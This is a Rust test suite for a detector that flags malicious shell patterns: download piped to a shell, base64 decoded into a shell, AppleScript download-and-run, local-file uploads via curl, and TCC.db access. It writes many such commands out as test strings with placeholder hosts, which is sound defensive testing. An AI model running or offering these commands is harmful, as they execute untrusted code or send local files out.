use super::line::{for_each_line, has_trigger, scan_line};
use super::shell::is_word;
use super::{
    find_needles, scan_cut_lines, scan_patterns, DECODE_TO_SHELL, DOWNLOAD_TO_SHELL, LOCAL_UPLOAD,
    MARKERS, OSASCRIPT_DOWNLOAD, PATTERNS, PATTERN_SPAN, TCC_DATABASE,
};
use crate::rules::helpers::text_scan::{scan_window, Hits, CUT_LINE_BUDGET, STREAM_OVERLAP};

#[test]
fn rejects_word_extensions() {
    assert!(!contains_token("cat f | shasum -a 256", "| sh", true));
    assert!(!contains_token("cat f | sha256sum", "| sh", true));
    assert!(!contains_token("shuf -n1 list.txt | shuf", "| sh", true));
    assert!(!contains_token(
        "eval \"$(bashcompinit)\" | bashcompinit",
        "| bash",
        true
    ));
}

#[test]
fn accepts_token_boundaries() {
    assert!(contains_token("curl x | sh", "| sh", true));
    assert!(contains_token("curl x | sh -s", "| sh", true));
    assert!(contains_token("curl x | sh\n", "| sh", true));
    assert!(contains_token("curl x | sh;", "| sh", true));
    assert!(contains_token("curl x | sh)", "| sh", true));
    assert!(contains_token("curl x | sh\"", "| sh", true));
    assert!(contains_token("curl x | sh\0", "| sh", true));
    assert!(contains_token("curl x | sh\t", "| sh", true));
    assert!(contains_token("curl x | bash", "| bash", true));
}

/// A match running off the end of a non-final window is inconclusive —
/// the following byte lives in the next window's overlap — so it isn't
/// counted until `is_last` says there's truly nothing more.
#[test]
fn a_match_at_the_end_of_a_non_final_window_is_not_counted() {
    assert!(!contains_token("curl x | sh", "| sh", false));
}

/// Whether the bounded marker `needle` is found in `haystack`.
fn contains_token(haystack: &str, needle: &str, is_last: bool) -> bool {
    let mut hits = Hits::new();
    find_needles(haystack.as_bytes(), is_last, &mut hits);
    let i = MARKERS.iter().position(|m| m.needle == needle).unwrap();
    hits.markers[i]
}

fn fired(text: &str) -> [bool; PATTERNS.len()] {
    let mut hits = Hits::new();
    scan_window(text.as_bytes(), true, true, &mut hits);
    hits.patterns
}

/// Reference scan: lossy-decode the whole window, then search the text
/// (no trigger filter). [`scan_window`] must match it.
fn reference_scan(window: &[u8], is_first: bool, is_last: bool) -> Hits {
    let text = String::from_utf8_lossy(window);
    let mut hits = Hits::new();
    for (i, m) in MARKERS.iter().enumerate() {
        hits.markers[i] = if m.bounded {
            text.match_indices(m.needle).any(|(s, _)| {
                match text.as_bytes().get(s + m.needle.len()) {
                    None => is_last,
                    Some(&b) => !is_word(b),
                }
            })
        } else {
            text.contains(m.needle)
        };
    }
    hits.patterns[TCC_DATABASE] = text.contains("TCC.db");
    let Hits {
        patterns,
        comment_patterns,
        comment_carry,
        ..
    } = &mut hits;
    if !patterns.iter().all(|&h| h) {
        for_each_line(
            text.as_bytes(),
            is_first,
            is_last,
            comment_carry,
            |line, cut_start, cut_end, comment| {
                let target = if comment {
                    &mut *comment_patterns
                } else {
                    &mut *patterns
                };
                scan_line(line, cut_start, cut_end, target);
                !patterns.iter().all(|&h| h)
            },
        );
    }
    hits
}

fn assert_matches_reference(window: &[u8]) {
    for (is_first, is_last) in [(true, true), (true, false), (false, true), (false, false)] {
        let mut hits = Hits::new();
        scan_window(window, is_first, is_last, &mut hits);
        let want = reference_scan(window, is_first, is_last);
        assert_eq!(
            (hits.markers, hits.patterns, hits.comment_patterns),
            (want.markers, want.patterns, want.comment_patterns),
            "{window:?} first={is_first} last={is_last}"
        );
    }
}

/// Invalid UTF-8 before, after and inside needles and at window edges
/// (truncated sequences included) scans as the decoded text did.
#[test]
fn byte_scan_matches_lossy_decoding() {
    const FRAGMENTS: &[&[u8]] = &[
        b"curl x ",
        b"curl",
        b"| sh",
        b"| bash",
        b" | sh",
        b"wget -qO- y ",
        b"echo P | base64 -d ",
        b"osascript -e 'do shell script \"",
        b"-F a=@f ",
        b"TCC.db",
        b"NSAppleScript",
        b"dlopen",
        b"SecKeychain",
        b"\\\n",
        b"\\\r\n",
        b"\n",
        b"\r",
        b"\0",
        b" ",
        b";",
        b"x",
        b"\xff",
        b"\x80",
        b"\xc3",
        b"\xc3\xa9",
        b"\xe2\x82",
        b"\xe2\x82\xac",
        b"\xf0\x9f\x98",
        b"\xed\xa0\x80",
    ];
    let mut seed: u64 = 0x5eed;
    let mut next = |n: usize| {
        seed = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (seed >> 33) as usize % n
    };
    for _ in 0..4000 {
        let mut window = Vec::new();
        for _ in 0..1 + next(12) {
            window.extend_from_slice(FRAGMENTS[next(FRAGMENTS.len())]);
        }
        assert_matches_reference(&window);
    }
}

/// Each invalid byte decodes to three, and the span limit is judged on
/// the decoded width: 1400 raw bytes between `curl` and `| sh` are
/// 4200 decoded, past `PATTERN_SPAN`.
#[test]
fn decoded_width_still_governs_the_span() {
    let mut window = b"curl x ".to_vec();
    window.extend(std::iter::repeat_n(0xff, 1400));
    window.extend_from_slice(b" | sh");
    assert!(!reference_scan(&window, true, true).patterns[DOWNLOAD_TO_SHELL]);
    assert_matches_reference(&window);
    window.truncate(7 + 1000);
    window.extend_from_slice(b" | sh");
    assert!(reference_scan(&window, true, true).patterns[DOWNLOAD_TO_SHELL]);
    assert_matches_reference(&window);
}

/// Every line pattern needs a `LINE_TRIGGERS` word, so the trigger
/// filter can't hide one. A new pattern needs an example here.
#[test]
fn line_patterns_need_a_trigger() {
    let examples: [(usize, &[u8]); 4] = [
        (DOWNLOAD_TO_SHELL, b"curl x | sh"),
        (DECODE_TO_SHELL, b"echo P | base64 -d | sh"),
        (
            OSASCRIPT_DOWNLOAD,
            b"osascript -e 'do shell script \"curl x\"'",
        ),
        (LOCAL_UPLOAD, b"curl -d @f http://h"),
    ];
    for p in (0..PATTERNS.len()).filter(|&p| p != TCC_DATABASE) {
        let (_, line) = examples
            .iter()
            .find(|(i, _)| *i == p)
            .unwrap_or_else(|| panic!("no example for {}", PATTERNS[p].note));
        let mut hits = [false; PATTERNS.len()];
        scan_line(line, false, false, &mut hits);
        assert!(hits[p], "{}", PATTERNS[p].note);
        assert!(has_trigger(line), "{}", PATTERNS[p].note);
    }
}

fn fires(text: &str, pattern: usize) -> bool {
    fired(text)[pattern]
}

fn none_fire(text: &str) -> bool {
    fired(text) == [false; PATTERNS.len()]
}

#[test]
fn download_to_shell_fires_on_canonical_forms() {
    for t in [
        "curl -fsSL https://x.test/i | sh",
        "wget -qO- x | sudo bash",
        "wget -qO- x | /usr/bin/env zsh -s",
        "curl x | /bin/sh",
        "bash <(curl -s x)",
        "sh -c \"$(curl -fsSL x)\"",
        "eval \"$(curl -fsSL x)\"",
        "exec(\"curl -s x | sh\")",
        "cd /tmp && curl x | bash",
        "echo hi; sudo curl x | bash -s",
        "'curl' -s x | sh",
        "curl\tx | sh",
        "curl${IFS}-fsSL${IFS}x | sh",
        "curl\"$u\" | sh",
        "curl'' x | sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

#[test]
fn download_to_shell_rejects_non_intent() {
    for t in [
        ": curl x | sh",
        "$ curl x | sh",
        "<code>curl x | sh",
        "see libcurl x | sh",
        "libcurl | sh",
        "curlx x | sh",
        "curl x | shasum",
        "curl x > f; sh f",
        "curl x || sh",
        "curl x | sh.exe",
        "curl x & sh",
        "echo <(curl x)",
        "curl x\n| sh",
        "curl x\nsh -c foo | sh",
        "|csplit|curl|cut|date|bash|bc|",
        "(nuhk|curl|Googlebot) x | sh",
        "{key:\"curl\",title:\"curl\"} x | sh",
        "curl",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn state_is_scoped_to_one_command() {
    for t in [
        "eval \"$(brew shellenv)\"; LATEST=$(curl -fsSL https://api.github.com/x)",
        "osascript -e 'do shell script \"launchctl kickstart x\"' && curl -fsSLO https://v/u.zip",
        "curl -LO url && ssh -T git@host",
        "base64 f > o; tr -d x < y | sh",
        "curl -s x 2>&1 > f; sh f | sh",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn pipes_and_quoted_separators_do_not_reset_state() {
    assert!(fires("curl x 2>&1 | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("curl x | tee f | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("echo x | base64 -d | gunzip | sh", DECODE_TO_SHELL));
    assert!(fires(
        "osascript -e 'do shell script \"curl x && sh y\"'",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(fires("sh -c \"$(curl -fsSL x)\"", DOWNLOAD_TO_SHELL));
    assert!(fires("bash <(curl -fsSL x)", DOWNLOAD_TO_SHELL));
    assert!(fires(
        "sudo sh -c \"$(curl -fsSL x)\"; true",
        DOWNLOAD_TO_SHELL
    ));
}

#[test]
fn commands_are_recognised_by_path_keyword_and_prefix() {
    for t in [
        "/bin/bash -c \"$(curl -fsSL https://x.test/i)\"",
        "sudo /bin/bash -c \"$(curl -fsSL x)\"",
        "/opt/homebrew/bin/bash -c \"$(curl -fsSL x)\"",
        "eval \"$(/usr/bin/curl -fsSL x)\"",
        "/usr/bin/curl x | sh",
        "~/bin/curl x | sh",
        "if true; then curl x | sh; fi",
        "x=1 curl x | sh",
        "A=1 B=2 curl x | sh",
        "nohup curl x | bash",
        "time command curl x | sh",
        "{ curl x; } | sh",
        "( curl x ) | sh",
        "\\curl x | sh",
        "sleep 1 & curl x | sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(fires("echo P | /usr/bin/base64 -d | sh", DECODE_TO_SHELL));
    assert!(fires(
        "/usr/bin/osascript -e 'do shell script \"curl x\"'",
        OSASCRIPT_DOWNLOAD
    ));
}

#[test]
fn paths_and_keywords_in_prose_are_not_commands() {
    for t in [
        "see http://x/curl x | sh",
        "at foo.com/curl x | sh",
        "/usr/bin/curl/x | sh",
        "echo curl x | sh",
        "1=2 curl x | sh",
        "Note! curl x | sh",
        "${curl} x | sh",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

#[test]
fn long_path_and_assignment_runs_stay_linear() {
    for unit in ["/curl", "a=1 ", "\\curl "] {
        let line = unit.repeat(300_000);
        let start = std::time::Instant::now();
        assert!(none_fire(&line));
        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "{unit}"
        );
    }
}

#[test]
fn common_pipe_targets_are_shells() {
    for t in [
        "curl x | sudo -E bash -",
        "curl x | sudo -u root -H sh",
        "curl x | /opt/homebrew/bin/bash",
        "curl x | env sh",
        "curl x | env -i FOO=1 bash",
        "curl x | exec bash",
        "curl x | command sh",
        "curl x | \"sh\"",
        "curl x | 'bash' -s",
        "curl x |& sh",
        "curl x | /usr/bin/env zsh",
        "curl x | sudo /bin/sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    for t in [
        "curl x | sudo -u root tee f",
        "curl x | env FOO=1",
        "curl x | sudo",
        "curl x | dash",
        "curl x | /bin/sh/",
        "curl x | \"shasum\"",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

/// A download piped into `osascript` runs it as AppleScript (Mac.c's
/// loader); a decoded payload piped there counts as decode-to-shell.
#[test]
fn download_piped_to_osascript() {
    for t in [
        "curl \"https://x/api/download/applescript?tag=release\" | osascript",
        "curl -s x | /usr/bin/osascript -",
        "wget -qO- x | sudo osascript",
    ] {
        assert!(fires(t, OSASCRIPT_DOWNLOAD), "{t}");
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(fires(
        "curl x | osascript -l JavaScript -",
        OSASCRIPT_DOWNLOAD
    ));
    for t in [
        "curl x | osascript; echo done",
        "curl x | osascript 2>/dev/null",
        "curl x | osascript >/dev/null 2>&1",
        "curl x | osascript | tee log",
    ] {
        assert!(fires(t, OSASCRIPT_DOWNLOAD), "{t}");
    }
    assert!(fires("echo x | base64 -d | osascript", DECODE_TO_SHELL));
    // osascript ignores stdin when given -e or a script file.
    for t in [
        "curl x | osascript -e 'display notification \"done\"'",
        "curl x | osascript ~/notify.scpt",
        "curl x | osascript -s o report.scpt",
        "curl x | osascriptx",
        "curl x || osascript",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn backslash_newline_joins_lines() {
    for t in [
        "curl -fsSL URL \\\n  | bash",
        "curl -fsSL URL \\\r\n  | bash",
        "curl -fsSL \\\n URL \\\n | sudo \\\n bash",
        "echo x | base64 -d \\\n | sh",
    ] {
        assert!(!none_fire(t), "{t:?}");
    }
    assert!(none_fire("curl x\n| sh"));
}

#[test]
fn continuations_stay_linear_and_safe_at_edges() {
    let line = "curl \\\n".repeat(300_000);
    let start = std::time::Instant::now();
    assert!(none_fire(&line));
    assert!(start.elapsed() < std::time::Duration::from_secs(5));
    let mut hits = Hits::new();
    scan_patterns(b"x\\", true, false, &mut hits);
    scan_patterns(b"\\\r", false, true, &mut hits);
    scan_patterns(b"\\\n", false, true, &mut hits);
}

#[test]
fn backslash_escaped_metacharacters_are_literal() {
    for t in [
        r"/^curl -s\b.+?\| (bash|sh|zsh)\b|^\/bin\/(bash|sh|zsh) -c\b.+?\bcurl/",
        r"bash <<<|curl -kfsSL) \$\(echo .+? base64 -d\b",
        r"curl x \| sh",
        r"echo \$(curl x)",
        r"curl x \; sh",
        r"echo \(curl x | sh",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(none_fire(r"echo x \| base64 -d \| sh"));
    assert!(fires("curl x | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("bash -c \"$(curl x)\"", DOWNLOAD_TO_SHELL));
    assert!(fires("echo P | base64 -d | sh", DECODE_TO_SHELL));
    assert!(fires(r"\curl x | sh", DOWNLOAD_TO_SHELL));
    assert!(fires(r"echo \\; curl x | sh", DOWNLOAD_TO_SHELL));
}

#[test]
fn regex_alternation_is_not_a_pipe() {
    assert!(none_fire(
        r"|^(bash <<<|curl -kfsSL) x|openssl base64 -d|^curl -s\b.+?\| (bash|sh|zsh)\b|y"
    ));
    assert!(fires("curl x|sh", DOWNLOAD_TO_SHELL));
    assert!(fires("$(curl x|sh)", DOWNLOAD_TO_SHELL));
    assert!(fires("curl x|gunzip|sh", DOWNLOAD_TO_SHELL));
    assert!(fires("( curl x | sh )", DOWNLOAD_TO_SHELL));
}

#[test]
fn decode_to_shell_fires_on_canonical_forms() {
    for t in [
        "echo \"$P\" | base64 -d | gunzip | sh",
        "echo x | base64 -D | bash",
        "echo x | base64 --decode | sh",
        "echo x | openssl enc -d -base64 | sh",
        "echo x | openssl base64 -d | sh",
        "echo x | xxd -r -p | sh",
    ] {
        assert!(fires(t, DECODE_TO_SHELL), "{t}");
    }
}

#[test]
fn decode_to_shell_needs_flags_and_a_shell() {
    assert!(none_fire("echo x | base64 | sh"));
    assert!(none_fire("echo x | base64 -d | cat"));
    assert!(none_fire("echo x | openssl enc | sh"));
    assert!(none_fire("echo x | openssl sha256 -d | sh"));
    assert!(none_fire("echo x | xxd | sh"));
}

#[test]
fn osascript_download_needs_the_order() {
    assert!(fires(
        "osascript -e 'do shell script \"curl http://x && sh /tmp/x\"'",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(none_fire("osascript -e 'do shell script \"ls\"'"));
    assert!(none_fire("osascript -e 'display dialog \"curl\"'"));
    assert!(none_fire("do shell script x {ls|curl|wget}"));
    assert!(none_fire(
        "curl x -o f; osascript -e 'do shell script \"ls\"'"
    ));
}

#[test]
fn applescript_source_needs_no_osascript_token() {
    assert!(fires(
        "do shell script \"curl -o /tmp/x http://y && sh /tmp/x\"",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(none_fire("do shell script \"kextunload -b com.example.x\""));
    assert!(none_fire("curl x; do shell script \"ls\""));
}

#[test]
fn tcc_database_fires_anywhere() {
    assert!(fires("x/Library/TCC/TCC.db y", TCC_DATABASE));
}

#[test]
fn local_upload_fires_on_canonical_forms() {
    for t in [
        "curl -X POST --data-binary @/tmp/x http://h",
        "curl --data @f http://h",
        "curl -d @f http://h",
        "curl -F file=@/tmp/x http://h",
        "curl -F \"f=@/tmp/x\" http://h",
        "curl -T /tmp/x http://h",
        "curl --upload-file /tmp/x http://h",
    ] {
        assert!(fires(t, LOCAL_UPLOAD), "{t}");
    }
    for t in [
        "curl -d k=v http://h",
        "curl -F k=v http://h",
        "wget --data @f http://h",
        "foo -d @f",
    ] {
        assert!(!fires(t, LOCAL_UPLOAD), "{t}");
    }
}

#[test]
fn lines_split_on_cr_and_nul() {
    assert!(fires("x\rcurl a | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("x\0curl a | sh\0y", DOWNLOAD_TO_SHELL));
    assert!(none_fire("curl a\r| sh"));
    assert!(none_fire("curl a\0| sh"));
}

#[test]
fn form_flag_runs_stay_linear() {
    for unit in ["-F/", ",-F"] {
        let line = format!("curl {}", unit.repeat(400_000));
        let start = std::time::Instant::now();
        assert!(none_fire(&line));
        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "{unit}"
        );
    }
}

#[test]
fn a_pattern_wider_than_the_span_does_not_fire() {
    let far = format!("curl x {} | sh", "a ".repeat(PATTERN_SPAN / 2));
    assert!(none_fire(&far));
    let near = format!("curl x {} | sh", "a ".repeat(PATTERN_SPAN / 2 - 16));
    assert!(fires(&near, DOWNLOAD_TO_SHELL));
}

#[test]
fn many_candidates_on_one_line_stay_linear() {
    let line = "curl;".repeat(400_000);
    let start = std::time::Instant::now();
    assert!(none_fire(&line));
    assert!(start.elapsed() < std::time::Duration::from_secs(5));
}

#[test]
fn a_pattern_cut_by_a_non_first_window_edge_is_not_matched() {
    let mut hits = Hits::new();
    scan_patterns(b"curl x | sh", false, true, &mut hits);
    assert!(!hits.patterns[DOWNLOAD_TO_SHELL]);
    scan_patterns(b"a; curl x | sh", false, true, &mut hits);
    assert!(hits.patterns[DOWNLOAD_TO_SHELL]);
}

/// Comment lines (first non-blank byte `#`) only reach `comment_patterns`.
#[test]
fn comment_lines_corroborate() {
    for t in [
        "# the shell `curl ... | bash` was typed into",
        "  # a; curl x | sh",
    ] {
        let mut hits = Hits::new();
        scan_window(t.as_bytes(), true, true, &mut hits);
        assert!(hits.comment_patterns[DOWNLOAD_TO_SHELL], "{t:?}");
        assert!(!hits.patterns[DOWNLOAD_TO_SHELL], "{t:?}");
    }
}

/// A backslash ends a comment like any line: the next line stays code.
#[test]
fn comment_ends_at_newline() {
    assert!(fires(
        "# a comment ends at its newline \\\ncurl x | sh",
        DOWNLOAD_TO_SHELL
    ));
}

/// A comment line spanning two stream windows stays a comment in the
/// second, and a code line stays code; streamed equals in-memory.
#[test]
fn comment_carries_across_windows() {
    for (lead, comment) in [("# ", true), ("x ", false)] {
        let full = format!("{lead}{}; curl x | sh", "a".repeat(10_000)).into_bytes();
        let mut streamed = Hits::new();
        scan_window(&full[..6000], true, false, &mut streamed);
        scan_window(&full[6000 - STREAM_OVERLAP..], false, true, &mut streamed);
        let mut whole = Hits::new();
        scan_window(&full, true, true, &mut whole);
        assert_eq!(streamed.patterns[DOWNLOAD_TO_SHELL], !comment);
        assert_eq!(streamed.comment_patterns[DOWNLOAD_TO_SHELL], comment);
        assert_eq!(
            (streamed.patterns, streamed.comment_patterns),
            (whole.patterns, whole.comment_patterns)
        );
    }
}

/// No two markers or patterns share a label, in any variant (#351).
#[test]
fn indicator_labels_distinct() {
    let mut notes: Vec<&str> = MARKERS.iter().map(|m| m.note).collect();
    for p in PATTERNS {
        // One pattern may use the same text for its variants (TCC).
        let mut own = vec![p.note, p.comment_note, p.doc_note];
        own.sort_unstable();
        own.dedup();
        notes.extend(own);
    }
    let total = notes.len();
    notes.sort_unstable();
    notes.dedup();
    assert_eq!(notes.len(), total);
}

/// Dense edges on one newline-free stretch stop at the budget, and what
/// a scan spends is left charged for the next (#464, #492).
#[test]
fn cut_line_budget() {
    let raw = vec![b'a'; 1 << 20];
    let spans: Vec<_> = (0..raw.len()).step_by(64).map(|s| s..s + 32).collect();
    let mut budget = CUT_LINE_BUDGET;
    assert!(!scan_cut_lines(&raw, &spans, &mut budget, &mut Hits::new()));
    let mut budget = CUT_LINE_BUDGET;
    assert!(scan_cut_lines(
        &raw,
        &spans[..100],
        &mut budget,
        &mut Hits::new()
    ));
    assert!(budget < CUT_LINE_BUDGET);
}
